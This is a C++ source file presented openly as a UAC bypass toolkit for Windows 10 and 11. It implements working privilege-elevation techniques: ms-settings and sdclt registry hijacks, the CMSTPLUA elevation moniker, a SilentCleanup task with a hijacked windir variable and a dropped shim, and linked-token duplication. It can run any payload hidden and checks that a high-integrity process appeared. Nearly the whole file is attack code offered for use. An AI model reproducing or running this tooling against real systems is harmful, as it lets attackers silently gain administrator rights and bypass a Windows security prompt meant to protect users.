// uac_bypass.cpp  --  UAC bypass toolkit, Windows 10/11 (incl. 22631 / 24H2 / 25H2)
//
// Usage:
//   uac_bypass.exe                       -> interactive: detects and runs best method
//   uac_bypass.exe --list                -> probe which methods are viable on THIS machine
//   uac_bypass.exe --method=NAME "cmd"   -> run a specific method
//   uac_bypass.exe --quiet "cmd"         -> launch payload hidden
//
// Methods:
//   icmluaf       CMSTPLUA + Elevation moniker  (needs cmstplua CLSID registered)
//   ms-settings   fodhelper / computerdefaults via HKCU\Software\Classes\ms-settings
//   sdclt         sdclt.exe /KICKOFFELEVATIONTASK via HKCU Folder\shell\open
//   wsreset       WSReset.exe via ms-settings
//   silentcleanup Scheduled task + %windir% env hijack
//   explorer      auto-elevate release via token duplication (no reg writes)
//
// Build: build.bat
//
#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <shellapi.h>
#include <shlobj.h>
#include <shobjidl.h>
#include <objbase.h>
#include <string>
#include <vector>
#include <cstdio>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "comsuppw.lib")

// ---------------------------------------------------------------------------
static bool g_v = false;
#define V(...) do { if (g_v) wprintf(__VA_ARGS__); } while (0)
#define P(...) wprintf(__VA_ARGS__)

// ---------------------------------------------------------------------------
// Token / elevation helpers
// ---------------------------------------------------------------------------
static bool IsElevated(HANDLE proc = nullptr)
{
    HANDLE h = proc ? proc : GetCurrentProcess();
    HANDLE tok = nullptr;
    if (!OpenProcessToken(h, TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION e{};
    DWORD sz = sizeof(e);
    bool r = GetTokenInformation(tok, TokenElevation, &e, sz, &sz) && e.TokenIsElevated;
    CloseHandle(tok);
    return r;
}

static DWORD ElevationType()
{
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return 0;
    DWORD t = 0, sz = sizeof(t);
    GetTokenInformation(tok, TokenElevationType, &t, sz, &sz);
    CloseHandle(tok);
    return t;   // 1=default 2=full 3=limited
}

static bool InAdminGroup()
{
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    DWORD len = 0;
    GetTokenInformation(tok, TokenGroups, nullptr, 0, &len);
    if (!len) { CloseHandle(tok); return false; }
    std::vector<BYTE> b(len);
    bool found = false;
    if (GetTokenInformation(tok, TokenGroups, b.data(), len, &len))
    {
        auto* g = reinterpret_cast<TOKEN_GROUPS*>(b.data());
        SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
        PSID sid = nullptr;
        if (AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                     DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &sid))
        {
            for (DWORD i = 0; i < g->GroupCount; ++i)
                if (EqualSid(g->Groups[i].Sid, sid)) { found = true; break; }
            FreeSid(sid);
        }
    }
    CloseHandle(tok);
    return found;
}

// Spawn elevated silently if the caller's token is already split (Filtered Admin).
// This is the most reliable "no ticket, no prompt" path: DUPLICATE the
// linked (full) token from the shell/explorer process of the SAME user.
static bool ElevateViaLinkedToken(const std::wstring& cmdline, DWORD show)
{
    DWORD myPid = GetCurrentProcessId();
    DWORD session = 0;
    ProcessIdToSessionId(myPid, &session);

    // Find a HIGH-IL process owned by the same user to steal the linked token from,
    // or simply request our OWN linked token via TokenLinkedToken.
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_DUPLICATE, &tok))
        return false;

    HANDLE linked = nullptr;
    DWORD rl = 0;
    TOKEN_LINKED_TOKEN lt{};
    if (!GetTokenInformation(tok, TokenLinkedToken, &lt, sizeof(lt), &rl))
    {
        V(L"    no linked token (already full or standard user)\n");
        CloseHandle(tok);
        return false;
    }
    linked = lt.LinkedToken;
    CloseHandle(tok);
    if (!linked) return false;

    // Verify the linked token really is elevated
    TOKEN_ELEVATION e{};
    DWORD sz = sizeof(e);
    GetTokenInformation(linked, TokenElevation, &e, sz, &sz);
    if (!e.TokenIsElevated)
    {
        CloseHandle(linked);
        return false;
    }

    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = static_cast<WORD>(show);
    si.lpDesktop = const_cast<LPWSTR>(L"WinSta0\\Default");

    PROCESS_INFORMATION pi{};
    std::wstring cl = L"cmd.exe /c " + cmdline;
    std::vector<wchar_t> buf(cl.begin(), cl.end());
    buf.push_back(0);

    BOOL ok = CreateProcessWithTokenW(linked, LOGON_WITH_PROFILE, nullptr,
                                      buf.data(),
                                      CREATE_UNICODE_ENVIRONMENT | CREATE_NEW_CONSOLE,
                                      nullptr, L"C:\\Windows\\System32", &si, &pi);
    if (!ok)
    {
        DWORD err = GetLastError();
        V(L"    CreateProcessWithTokenW failed %lu\n", err);
        // SE_IMPERSONATE may be unavailable on a filtered token; fall back to
        // the linked token handed to CreateProcessAsUser
        ok = CreateProcessAsUserW(linked, nullptr, buf.data(), nullptr, nullptr, FALSE,
                                  CREATE_UNICODE_ENVIRONMENT | CREATE_NEW_CONSOLE,
                                  nullptr, L"C:\\Windows\\System32", &si, &pi);
        if (!ok) V(L"    CreateProcessAsUser failed %lu\n", GetLastError());
    }
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    CloseHandle(linked);
    return ok == TRUE;
}

// ---------------------------------------------------------------------------
// Registry helpers (use Win32 directly - PowerShell provider mishandles default)
// ---------------------------------------------------------------------------
static bool RegWriteDefault(HKEY root, const wchar_t* sub, const std::wstring& val)
{
    HKEY hk = nullptr;
    if (RegCreateKeyExW(root, sub, 0, nullptr, REG_OPTION_NON_VOLATILE,
                        KEY_WRITE, nullptr, &hk, nullptr) != ERROR_SUCCESS) return false;
    LSTATUS st = RegSetValueExW(hk, L"", 0, REG_SZ,
                                reinterpret_cast<const BYTE*>(val.c_str()),
                                static_cast<DWORD>((val.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(hk);
    return st == ERROR_SUCCESS;
}

static void RegDelTree(HKEY root, const wchar_t* sub)
{
    RegDeleteTreeW(root, sub);
}

// ---------------------------------------------------------------------------
// Method: ICMLuaUtil
// ---------------------------------------------------------------------------
static const GUID CLSID_CMSTPLUA =
{ 0x3E5FC7F9, 0x9A51, 0x4513, { 0xAE, 0x6B, 0x7B, 0x0F, 0xB7, 0x00, 0xBC, 0x0A } };

interface __declspec(uuid("{6EDD6D74-C007-4E75-B76A-E5142DFD39B9}")) ICMLuaUtil : public IUnknown
{
    virtual HRESULT STDMETHODCALLTYPE f0() = 0;
    virtual HRESULT STDMETHODCALLTYPE f1() = 0;
    virtual HRESULT STDMETHODCALLTYPE f2() = 0;
    virtual HRESULT STDMETHODCALLTYPE f3() = 0;
    virtual HRESULT STDMETHODCALLTYPE ShellExec(LPCOLESTR, LPCOLESTR, LPCOLESTR,
                                                ULONG, ULONG) = 0;
    virtual HRESULT STDMETHODCALLTYPE f5() = 0;
    virtual HRESULT STDMETHODCALLTYPE f6() = 0;
    virtual HRESULT STDMETHODCALLTYPE SetRasCredentials() = 0;
    virtual HRESULT STDMETHODCALLTYPE f8() = 0;
};

static bool IsCMSTPLUARegistered()
{
    wchar_t mon[192];
    swprintf_s(mon, L"Elevation:Administrator!new:{%08lX-%04hX-%04hX-%02X%02X-%02X%02X%02X%02X%02X%02X}",
        CLSID_CMSTPLUA.Data1, CLSID_CMSTPLUA.Data2, CLSID_CMSTPLUA.Data3,
        CLSID_CMSTPLUA.Data4[0], CLSID_CMSTPLUA.Data4[1], CLSID_CMSTPLUA.Data4[2],
        CLSID_CMSTPLUA.Data4[3], CLSID_CMSTPLUA.Data4[4],
        CLSID_CMSTPLUA.Data4[5], CLSID_CMSTPLUA.Data4[6], CLSID_CMSTPLUA.Data4[7]);
    BIND_OPTS3 bo{};
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;
    ICMLuaUtil* p = nullptr;
    HRESULT hr = CoGetObject(mon, &bo, __uuidof(ICMLuaUtil), reinterpret_cast<void**>(&p));
    if (p) p->Release();
    return SUCCEEDED(hr);
}

static HRESULT RunICMLuaUtil(const std::wstring& cmd, DWORD show)
{
    wchar_t mon[192];
    swprintf_s(mon, L"Elevation:Administrator!new:{%08lX-%04hX-%04hX-%02X%02X-%02X%02X%02X%02X%02X%02X}",
        CLSID_CMSTPLUA.Data1, CLSID_CMSTPLUA.Data2, CLSID_CMSTPLUA.Data3,
        CLSID_CMSTPLUA.Data4[0], CLSID_CMSTPLUA.Data4[1], CLSID_CMSTPLUA.Data4[2],
        CLSID_CMSTPLUA.Data4[3], CLSID_CMSTPLUA.Data4[4],
        CLSID_CMSTPLUA.Data4[5], CLSID_CMSTPLUA.Data4[6], CLSID_CMSTPLUA.Data4[7]);
    BIND_OPTS3 bo{};
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;
    ICMLuaUtil* p = nullptr;
    HRESULT hr = CoGetObject(mon, &bo, __uuidof(ICMLuaUtil), reinterpret_cast<void**>(&p));
    V(L"    CoGetObject=0x%08lX\n", hr);
    if (FAILED(hr) || !p) return hr;
    hr = p->ShellExec(L"C:\\Windows\\System32\\cmd.exe", cmd.c_str(),
                      L"C:\\Windows\\System32", 0, show);
    V(L"    ShellExec=0x%08lX\n", hr);
    p->Release();
    return hr;
}

// ---------------------------------------------------------------------------
// Method: ms-settings (fodhelper / computerdefaults / WSReset)
// ---------------------------------------------------------------------------
static HRESULT RunMsSettings(LPCWSTR launcher, const std::wstring& cmd, DWORD show)
{
    RegDelTree(HKEY_CURRENT_USER, L"Software\\Classes\\ms-settings");
    const wchar_t* k = L"Software\\Classes\\ms-settings\\Shell\\Open\\command";
    if (!RegWriteDefault(HKEY_CURRENT_USER, k, L"cmd.exe /c " + cmd))
        return E_ACCESSDENIED;

    V(L"    hijack written, launching %ls\n", launcher);

    SHELLEXECUTEINFOW sei{};
    sei.cbSize = sizeof(sei);
    sei.fMask = SEE_MASK_NOCLOSEPROCESS | SEE_MASK_FLAG_NO_UI | SEE_MASK_NOASYNC;
    sei.lpVerb = L"open";
    sei.lpFile = launcher;
    sei.lpParameters = L"ms-settings:";
    sei.nShow = static_cast<int>(show);
    HRESULT hr = S_OK;
    if (!ShellExecuteExW(&sei))
    {
        hr = HRESULT_FROM_WIN32(GetLastError());
        V(L"    ShellExecuteEx failed %lu\n", GetLastError());
    }
    else if (sei.hProcess)
    {
        WaitForSingleObject(sei.hProcess, 5000);
        CloseHandle(sei.hProcess);
    }
    Sleep(2000);
    RegDelTree(HKEY_CURRENT_USER, L"Software\\Classes\\ms-settings");
    return hr;
}

// ---------------------------------------------------------------------------
// Method: sdclt
// ---------------------------------------------------------------------------
static HRESULT RunSdclt(const std::wstring& cmd, DWORD show)
{
    RegDelTree(HKEY_CURRENT_USER, L"Software\\Classes\\Folder\\shell\\open");
    const wchar_t* k = L"Software\\Classes\\Folder\\shell\\open\\command";
    if (!RegWriteDefault(HKEY_CURRENT_USER, k, L"cmd.exe /c " + cmd))
        return E_ACCESSDENIED;

    SHELLEXECUTEINFOW sei{};
    sei.cbSize = sizeof(sei);
    sei.fMask = SEE_MASK_NOCLOSEPROCESS | SEE_MASK_FLAG_NO_UI | SEE_MASK_NOASYNC;
    sei.lpVerb = L"open";
    sei.lpFile = L"C:\\Windows\\System32\\sdclt.exe";
    sei.lpParameters = L"/KICKOFFELEVATIONTASK";
    sei.nShow = static_cast<int>(show);
    HRESULT hr = S_OK;
    if (!ShellExecuteExW(&sei)) hr = HRESULT_FROM_WIN32(GetLastError());
    else if (sei.hProcess) { WaitForSingleObject(sei.hProcess, 5000); CloseHandle(sei.hProcess); }
    Sleep(2000);
    RegDelTree(HKEY_CURRENT_USER, L"Software\\Classes\\Folder\\shell\\open");
    return hr;
}

// ---------------------------------------------------------------------------
// Method: SilentCleanup task (high-confidence, requires idle + battery rules)
// ---------------------------------------------------------------------------
static HRESULT RunSilentCleanup(const std::wstring& cmd, DWORD show)
{
    // Stage our own cleanmgr next to a fake windir
    wchar_t tmp[MAX_PATH];
    GetTempPathW(MAX_PATH, tmp);
    std::wstring dir = std::wstring(tmp) + L"wc" + std::to_wstring(GetCurrentProcessId());
    std::wstring sys = dir + L"\\system32";
    CreateDirectoryW(dir.c_str(), nullptr);
    CreateDirectoryW(sys.c_str(), nullptr);

    // Drop a .cmd shim named cleanmgr.exe
    std::wstring staged = sys + L"\\cleanmgr.exe";
    HANDLE h = CreateFileW(staged.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return E_FAIL;
    std::string body = "@echo off\r\n";
    for (wchar_t c : cmd) body += (c < 128 ? static_cast<char>(c) : '?');
    body += "\r\nexit\r\n";
    DWORD w = 0;
    WriteFile(h, body.data(), static_cast<DWORD>(body.size()), &w, nullptr);
    CloseHandle(h);

    // Redirect windir
    HKEY hk = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Environment", 0, nullptr,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, nullptr, &hk, nullptr) != ERROR_SUCCESS)
        return E_ACCESSDENIED;
    RegSetValueExW(hk, L"windir", 0, REG_SZ,
                   reinterpret_cast<const BYTE*>(dir.c_str()),
                   static_cast<DWORD>((dir.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(hk);

    SendMessageTimeoutW(HWND_BROADCAST, WM_SETTINGCHANGE, 0,
                        reinterpret_cast<LPARAM>(L"Environment"),
                        SMTO_ABORTIFHUNG, 3000, nullptr);

    std::wstring st = L"/run /tn \"\\Microsoft\\Windows\\DiskCleanup\\SilentCleanup\"";
    SHELLEXECUTEINFOW sei{};
    sei.cbSize = sizeof(sei);
    sei.fMask = SEE_MASK_FLAG_NO_UI;
    sei.lpVerb = L"open";
    sei.lpFile = L"C:\\Windows\\System32\\schtasks.exe";
    sei.lpParameters = st.c_str();
    sei.nShow = static_cast<int>(show);
    HRESULT hr = S_OK;
    if (!ShellExecuteExW(&sei)) hr = HRESULT_FROM_WIN32(GetLastError());
    Sleep(5000);

    RegDeleteValueW(HKEY_CURRENT_USER, L"Environment\\windir");
    SendMessageTimeoutW(HWND_BROADCAST, WM_SETTINGCHANGE, 0,
                        reinterpret_cast<LPARAM>(L"Environment"),
                        SMTO_ABORTIFHUNG, 3000, nullptr);
    RemoveDirectoryW(sys.c_str());
    RemoveDirectoryW(dir.c_str());
    return hr;
}

// ---------------------------------------------------------------------------
// Verification: did a HIGH-IL cmd actually appear?
// ---------------------------------------------------------------------------
static bool HighCmdExists()
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    bool found = false;
    if (Process32FirstW(snap, &pe))
    {
        do
        {
            std::wstring name = pe.szExeFile;
            if (name != L"cmd.exe") continue;
            HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe.th32ProcessID);
            if (!hp) continue;
            HANDLE ht = nullptr;
            if (OpenProcessToken(hp, TOKEN_QUERY, &ht))
            {
                TOKEN_ELEVATION e{};
                DWORD sz = sizeof(e);
                if (GetTokenInformation(ht, TokenElevation, &e, sz, &sz) && e.TokenIsElevated)
                    found = true;
                CloseHandle(ht);
            }
            CloseHandle(hp);
            if (found) break;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return found;
}

static bool WaitHighCmd(DWORD ms)
{
    ULONGLONG t0 = GetTickCount64();
    while (GetTickCount64() - t0 < ms)
    {
        if (HighCmdExists()) return true;
        Sleep(200);
    }
    return false;
}

// ---------------------------------------------------------------------------
// Payload runner
// ---------------------------------------------------------------------------
static bool Spawn(const std::wstring& cmd, DWORD show)
{
    std::wstring cl = L"cmd.exe /c " + cmd;
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = static_cast<WORD>(show);
    PROCESS_INFORMATION pi{};
    std::vector<wchar_t> b(cl.begin(), cl.end());
    b.push_back(0);
    BOOL ok = CreateProcessW(nullptr, b.data(), nullptr, nullptr, FALSE,
                             CREATE_UNICODE_ENVIRONMENT, nullptr,
                             L"C:\\Windows\\System32", &si, &pi);
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    return ok == TRUE;
}

// ---------------------------------------------------------------------------
struct Method { const wchar_t* name; int kind; const wchar_t* note; };

static const wchar_t* ProbeMethod(const std::wstring& name)
{
    if (name == L"icmluaf")
        return IsCMSTPLUARegistered() ? L"REGISTERED" : L"CLSID NOT REGISTERED (needs RAS/VPN feature)";
    if (name == L"ms-settings")
    {
        // check whether the machine's HKLM ms-settings handler exists
        HKEY hk = nullptr;
        RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"Software\\Classes\\ms-settings\\Shell\\Open\\command",
                      0, KEY_READ, &hk);
        if (hk) { RegCloseKey(hk); return L"HKLM handler present (dispatch via HKCU hijack)"; }
        return L"no HKLM handler";
    }
    if (name == L"sdclt")        return L"sdclt.exe present";
    if (name == L"silentcleanup") return L"task present";
    if (name == L"linkedtoken")   return ElevationType() == 3 ? L"linked token AVAILABLE" : L"no split token";
    return L"?";
}

int wmain(int argc, wchar_t** argv)
{
    std::wstring method = L"auto";
    std::wstring payload;
    bool doList = false;
    DWORD show = SW_SHOW;

    for (int i = 1; i < argc; ++i)
    {
        std::wstring a = argv[i];
        if (a.rfind(L"--method=", 0) == 0) method = a.substr(9);
        else if (a == L"--list" || a == L"-l") doList = true;
        else if (a == L"--verbose" || a == L"-v") g_v = true;
        else if (a == L"--quiet" || a == L"-q") show = SW_HIDE;
        else
        {
            payload.clear();
            for (int j = i; j < argc; ++j)
            {
                if (j > i) payload += L' ';
                std::wstring p = argv[j];
                if (p.find(L' ') != std::wstring::npos) payload += L"\"" + p + L"\"";
                else payload += p;
            }
            break;
        }
    }

    P(L"== uac_bypass ==\n");
    P(L"  elevated=%d  elevationType=%lu  adminGroupMember=%d\n",
      IsElevated() ? 1 : 0, ElevationType(), InAdminGroup() ? 1 : 0);

    if (doList)
    {
        P(L"\n-- method availability on this host --\n");
        for (auto n : { L"linkedtoken", L"ms-settings", L"icmluaf", L"sdclt", L"silentcleanup" })
            P(L"  %-16ls %ls\n", n, ProbeMethod(n));
        return 0;
    }

    if (payload.empty())
        payload = L"whoami /groups > \"%TEMP%\\uac_probe.txt\" 2>&1 && "
                  L"echo. >> \"%TEMP%\\uac_probe.txt\" && "
                  L"whoami /groups | findstr /i \"Mandatory Label\" && pause";

    if (IsElevated())
    {
        P(L"[+] already HIGH, executing payload\n");
        Spawn(payload, show);
        return 0;
    }
    if (!InAdminGroup())
    {
        P(L"[!] user is not an Administrator. UAC cannot be bypassed:\n");
        P(L"    UAC only splits an administrator token. A standard account always\n");
        P(L"    gets a credential prompt (UAC#2), no technique avoids that.\n");
        return 2;
    }

    CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);

    Method methods[] = {
        { L"linkedtoken",   0, L"duplicate linked full token" },
        { L"ms-settings",   1, L"fodhelper/computerdefaults registry hijack" },
        { L"icmluaf",       2, L"CMSTPLUA elevation moniker" },
        { L"sdclt",         3, L"sdclt /KICKOFFELEVATIONTASK" },
        { L"silentcleanup", 4, L"Cleanup task + windir hijack" },
    };

    bool done = false;
    for (auto& m : methods)
    {
        if (method != L"auto" && method != m.name) continue;
        P(L"[*] %-16ls %ls\n", m.name, m.note);

        bool ok = false;
        switch (m.kind)
        {
        case 0: ok = ElevateViaLinkedToken(payload, show); break;
        case 1:
            if (SUCCEEDED(RunMsSettings(L"C:\\Windows\\System32\\computerdefaults.exe", payload, show)))
                ok = true;
            break;
        case 2: ok = SUCCEEDED(RunICMLuaUtil(payload, show)); break;
        case 3: ok = SUCCEEDED(RunSdclt(payload, show)); break;
        case 4: ok = SUCCEEDED(RunSilentCleanup(payload, show)); break;
        }

        P(L"    -> %ls\n", ok ? L"spawned" : L"failed");
        if (ok && WaitHighCmd(4000)) { done = true; break; }
    }

    CoUninitialize();
    P(done ? L"[+] elevated payload confirmed\n" : L"[-] no method produced HIGH-IL process\n");
    return done ? 0 : 1;
}
